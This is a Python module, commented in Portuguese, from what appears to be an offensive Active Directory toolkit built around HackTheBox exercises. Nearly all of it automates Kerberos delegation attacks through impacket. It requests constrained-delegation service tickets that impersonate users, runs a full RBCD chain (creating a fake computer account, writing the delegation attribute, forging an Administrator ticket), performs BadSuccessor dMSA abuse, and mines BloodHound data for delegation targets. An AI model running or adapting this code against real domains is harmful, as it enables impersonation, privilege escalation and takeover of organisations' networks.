"""
Delegation abuse module.
Técnicas: Constrained (getST + S4U2Self/Proxy), RBCD, Unconstrained monitor.
Referência: eighteen.htb, hercules.htb, nanocorp.htb, pirate.htb writeups.
"""
import subprocess
import re
from pathlib import Path
from rich.console import Console

console = Console()


def _run(cmd: list[str], dry_run: bool = False) -> tuple[int, str, str]:
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    if dry_run:
        return 0, "<dry-run>", ""
    r = subprocess.run(cmd, capture_output=True, text=True)
    if r.stdout:
        console.print(r.stdout, end="")
    if r.returncode != 0 and r.stderr:
        console.print(f"[red]{r.stderr}[/red]", end="")
    return r.returncode, r.stdout, r.stderr


def get_service_ticket(domain: str, dc: str, user: str,
                        password: str | None, ntlm_hash: str | None,
                        spn: str, impersonate: str,
                        loot_dir: Path, altservice: str | None = None,
                        dry_run: bool = False) -> Path | None:
    """
    impacket-getST — S4U2Self + S4U2Proxy para impersonar usuário via constrained delegation.
    altservice: rebrand do ticket (ex: cifs/dc01 → http/dc01).
    Ref: pirate.htb — getST -altservice para cross-service ticket.
    """
    console.print(f"\n[red][*] getST — impersonando '{impersonate}' via SPN '{spn}'[/red]")
    if altservice:
        console.print(f"[dim]    altservice: {altservice}[/dim]")

    out = loot_dir / "tickets" / f"st_{impersonate.replace('@','_').replace('/','_')}"
    out.parent.mkdir(parents=True, exist_ok=True)

    creds = f"{domain}/{user}"
    cmd = ["impacket-getST",
           "-spn", spn,
           "-impersonate", impersonate,
           "-dc-ip", dc,
           "-out", str(out),
           ]
    if altservice:
        cmd += ["-altservice", altservice]
    if password:
        cmd += ["-p", password]
        cmd.append(creds)
    elif ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]
        cmd.append(creds)

    rc, stdout, _ = _run(cmd, dry_run)
    ccache = Path(str(out) + ".ccache")

    if dry_run:
        console.print(f"[dim][dry-run] ST → {ccache}[/dim]")
        return ccache

    if ccache.exists():
        console.print(f"[green][+] Service Ticket → {ccache}[/green]")
        console.print(f"[cyan]    export KRB5CCNAME={ccache}[/cyan]")
        return ccache

    console.print("[red][-] getST falhou. Verificar SPN e permissão de delegação.[/red]")
    return None


def rbcd_attack(domain: str, dc: str, attacker_user: str,
                attacker_pass: str | None, attacker_hash: str | None,
                target_computer: str, fake_computer: str, fake_pass: str,
                loot_dir: Path, dry_run: bool = False) -> Path | None:
    """
    Resource-Based Constrained Delegation (RBCD) — 4 passos:
    1. Criar conta de máquina fake
    2. Atribuir msDS-AllowedToActOnBehalfOfOtherIdentity no alvo
    3. getST com S4U
    4. PsExec via ticket
    """
    console.print(f"\n[red][*] RBCD — alvo: {target_computer} | fake: {fake_computer}$[/red]")

    # Passo 1: Criar fake computer (via impacket-addcomputer)
    console.print(f"[dim][1/3] Criar {fake_computer}$...[/dim]")
    cmd1 = [
        "impacket-addcomputer",
        f"{domain}/{attacker_user}",
        "-computer-name", f"{fake_computer}$",
        "-computer-pass", fake_pass,
        "-dc-ip", dc,
    ]
    if attacker_pass:
        cmd1 += ["-p", attacker_pass]
    elif attacker_hash:
        lm, nt = _split_hash(attacker_hash)
        cmd1 += ["-hashes", f"{lm}:{nt}"]
    _run(cmd1, dry_run)

    # Passo 2: Configurar RBCD no alvo
    console.print(f"[dim][2/3] Configurar msDS-AllowedToActOnBehalfOfOtherIdentity em {target_computer}...[/dim]")
    cmd2 = [
        "impacket-rbcd",
        f"{domain}/{attacker_user}",
        "-delegate-to", f"{target_computer}$",
        "-delegate-from", f"{fake_computer}$",
        "-action", "write",
        "-dc-ip", dc,
    ]
    if attacker_pass:
        cmd2 += ["-p", attacker_pass]
    elif attacker_hash:
        lm, nt = _split_hash(attacker_hash)
        cmd2 += ["-hashes", f"{lm}:{nt}"]
    _run(cmd2, dry_run)

    # Passo 3: getST com fake computer
    console.print(f"[dim][3/3] getST via {fake_computer}$...[/dim]")
    ccache = get_service_ticket(
        domain, dc,
        user=f"{fake_computer}$",
        password=fake_pass,
        ntlm_hash=None,
        spn=f"cifs/{target_computer}",
        impersonate="Administrator",
        loot_dir=loot_dir,
        dry_run=dry_run,
    )
    return ccache


def find_delegation_targets(bloodhound_dir: Path) -> dict[str, list]:
    """
    Extrai do BloodHound: unconstrained, constrained, RBCD targets.
    """
    import json
    targets = {"unconstrained": [], "constrained": [], "rbcd": []}
    for jf in bloodhound_dir.glob("*computers*.json"):
        try:
            data = json.loads(jf.read_text())
            for node in data.get("data", []):
                props = node.get("Properties", {})
                name = props.get("name", "?")
                if props.get("unconstraineddelegation"):
                    targets["unconstrained"].append(name)
                if props.get("allowedtodelegate"):
                    for spn in props["allowedtodelegate"]:
                        targets["constrained"].append({"computer": name, "spn": spn})
        except Exception:
            pass

    if any(targets.values()):
        console.print("\n[bold yellow][!] Delegation targets:[/bold yellow]")
        for k, v in targets.items():
            if v:
                console.print(f"  [cyan]{k}[/cyan]: {v[:5]}")
    return targets


def badsuccessor(domain: str, dc: str, user: str,
                 password: str | None, ntlm_hash: str | None,
                 target_account: str, loot_dir: Path,
                 dry_run: bool = False) -> Path | None:
    """
    BadSuccessor (CVE-2025-62215) — dMSA delegation abuse em Windows Server 2025.
    impacket-getTGT -dmsa: obtém TGT com privilégios da conta alvo (DA via dMSA).
    Ref: eighteen.htb — único exploit que funciona em Server 2025 dMSA.
    Requer: permissão de criação de dMSA no domínio + Windows Server 2025.
    """
    console.print(f"\n[red][*] BadSuccessor (CVE-2025-62215) → {target_account}[/red]")
    console.print("[yellow][!] Alvo deve ser Windows Server 2025 com dMSA habilitado.[/yellow]")

    out = loot_dir / "tickets" / f"badsuccessor_{target_account.replace('@','_')}"
    out.parent.mkdir(parents=True, exist_ok=True)

    creds = f"{domain}/{user}"
    cmd = ["impacket-getTGT", creds,
           "-dc-ip", dc,
           "-dmsa", target_account,
           "-out", str(out)]
    if password:
        cmd += ["-p", password]
    elif ntlm_hash:
        lm, nt = _split_hash(ntlm_hash)
        cmd += ["-hashes", f"{lm}:{nt}"]

    rc, stdout, _ = _run(cmd, dry_run)
    ccache = Path(str(out) + ".ccache")

    if dry_run:
        console.print(f"[dim][dry-run] dMSA TGT → {ccache}[/dim]")
        return ccache

    if ccache.exists():
        console.print(f"[green][+] dMSA TGT (BadSuccessor) → {ccache}[/green]")
        console.print(f"[cyan]    export KRB5CCNAME={ccache}[/cyan]")
        return ccache

    console.print("[red][-] BadSuccessor falhou. Verificar versão do SO (Server 2025) e permissão dMSA.[/red]")
    return None


def _split_hash(h: str) -> tuple[str, str]:
    if ":" in h:
        parts = h.split(":")
        return (parts[0] or "aad3b435b51404eeaad3b435b51404ee"), parts[-1]
    return "aad3b435b51404eeaad3b435b51404ee", h
